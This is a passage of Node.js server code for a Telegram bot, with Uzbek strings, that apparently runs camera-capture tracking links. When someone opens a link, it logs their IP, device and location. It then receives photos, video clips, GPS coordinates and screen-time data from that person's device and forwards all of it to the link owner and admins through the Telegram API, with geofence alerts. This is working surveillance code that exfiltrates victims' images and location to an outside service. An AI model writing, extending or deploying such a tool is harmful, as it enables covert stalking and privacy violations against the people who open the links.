    if (!link.openedBy[fpKey]) {
      link.openedBy[fpKey] = { ua: ua.substring(0, 120), ip, time: new Date().toLocaleString('uz-UZ') };
    }
    saveDb();

    const owner = link.ownerId || FALLBACK_OWNER;
    getIpDetails(req).then(info => {
      const text = `🔔 <b>Havola ochildi</b>\n🔗 <code>${esc(link.id || req.params.id)}</code>\n👤 Egasi: <code>${esc(owner)}</code>\n🌐 <code>${esc(info.ip)}</code> (${esc(info.location)})\n🚪 ${link.usedCount || 0}/${link.maxUses ?? '∞'}\n📱 ${esc(ua.substring(0, 80))}`;
      bot.telegram.sendMessage(owner, text, { parse_mode: 'HTML' }).catch(() => {});
      sendToLogChannel(text);
    }).catch(() => {});

    res.json({
      type: link.type, content: link.content, imageUrl: link.imageUrl,
      maxUses: link.maxUses, usedCount: link.usedCount
    });
  } catch (e) {
    res.status(500).json({ error: 'Server xatosi' });
  }
});

app.post('/api/capture', upload.single('photo'), async (req, res) => {
  const photo = req.file;
  try {
    if (!photo) return res.status(400).json({ error: 'Rasm yo\'q' });
    const { time, lat, lon, sendLocation, linkId, deviceInfo, screenTime, cameraType } = req.body;

    const link = db.links[linkId];
    if (link && link.active === false) {
      fs.existsSync(photo.path) && fs.unlinkSync(photo.path);
      return res.status(403).json({ error: 'To\'xtatilgan' });
    }

    const rlKey = `${(req.headers['x-forwarded-for'] || req.ip || '')}|${linkId || ''}`;
    const now = Date.now();
    if (now - (rateLimit.get(rlKey) || 0) < 1200) {
      fs.existsSync(photo.path) && fs.unlinkSync(photo.path);
      return res.status(429).json({ error: 'Juda tez' });
    }
    rateLimit.set(rlKey, now);
    if (rateLimit.size > 10000) rateLimit.clear();

    const ownerId = link?.ownerId || FALLBACK_OWNER;
    let parsedDevice = null;
    try { parsedDevice = deviceInfo ? JSON.parse(deviceInfo) : null; } catch (e) {}

    const ipDetails = await getIpDetails(req);

    db.reports.push({
      id: uuidv4().substring(0, 8), linkId, userId: ownerId, cameraType,
      time, ip: ipDetails.ip, device: parsedDevice, screenTime, lat, lon, createdAt: Date.now()
    });
    saveDb();

    res.json({ ok: true });

    await sendReportToTelegram(photo.path, {
      time, ownerId, deviceInfo: parsedDevice, screenTime, linkId, cameraType, ipDetails, lat, lon
    });

    if (lat && lon) {
      const nlat = parseFloat(lat), nlon = parseFloat(lon);
      if (!isNaN(nlat) && !isNaN(nlon)) {
        await checkGeofences(ownerId, nlat, nlon);
        if (sendLocation === 'true') {
          const recips = new Set();
          if (ownerId === SUPER_ADMIN_ID) ADMIN_IDS.forEach(id => recips.add(id));
          else if (ownerId) recips.add(ownerId);
          if (db.settings.logChannel) recips.add(db.settings.logChannel);
          for (const rec of recips) bot.telegram.sendLocation(rec, nlat, nlon).catch(() => {});
        }
      }
    }
  } catch (e) {
    console.error('Capture:', e.message);
    if (!res.headersSent) res.status(500).json({ error: 'Server xatosi' });
  } finally {
    if (photo?.path) setTimeout(() => { try { fs.existsSync(photo.path) && fs.unlinkSync(photo.path); } catch (e) {} }, 3000);
  }
});

app.post('/api/video', upload.single('video'), async (req, res) => {
  const v = req.file;
  try {
    if (!v) return res.status(400).json({ error: 'Video yo\'q' });
    const { linkId, time } = req.body;
    const link = db.links[linkId];
    const ownerId = link?.ownerId || FALLBACK_OWNER;
    const recips = new Set();
    if (ownerId === SUPER_ADMIN_ID) ADMIN_IDS.forEach(id => recips.add(id));
    else if (ownerId) recips.add(ownerId);
    if (db.settings.logChannel) recips.add(db.settings.logChannel);
    res.json({ ok: true });
    const url = `https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendVideo`;
    for (const chatId of recips) {
      const fd = new FormData();
      fd.append('chat_id', chatId);
      fd.append('video', fs.createReadStream(v.path), { filename: v.originalname || 'clip.mp4' });
      fd.append('caption', `🎥 Video #link_${esc(linkId)}\n🕒 ${esc(time || '')}`);
      fd.append('parse_mode', 'HTML');
      await axios.post(url, fd, { headers: fd.getHeaders() }).catch(() => {});
    }
  } catch (e) {
  } finally {
    if (v?.path) setTimeout(() => { try { fs.existsSync(v.path) && fs.unlinkSync(v.path); } catch (e) {} }, 4000);
  }
});

// Auto cleanup (7 kun)
setInterval(() => {
  const cutoff = Date.now() - 7 * 24 * 60 * 60 * 1000;
  const before = db.reports.length;
  db.reports = db.reports.filter(r => !r.createdAt || r.createdAt >= cutoff);
  if (db.reports.length !== before) saveDb();
}, 3600 * 1000);

// ================== ISHGA TUSHIRISH ==================
app.listen(PORT, () => {
  console.log(`🌐 Server: ${HOST_URL} (port ${PORT})`);
});

bot.telegram.setMyCommands([
  { command: 'start', description: 'Boshlash' },
  { command: 'cancel', description: 'Bekor qilish' },
  { command: 'help', description: 'Yordam' }
]).catch(() => {});

bot.launch({ dropPendingUpdates: true })
  .then(() => console.log('🤖 Bot ishga tushdi!'))
  .catch(e => console.error('❌ Bot xatosi:', e.message));

process.on('unhandledRejection', e => console.error('Unhandled:', e?.message || e));
process.on('uncaughtException', e => console.error('Uncaught:', e?.message || e));
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
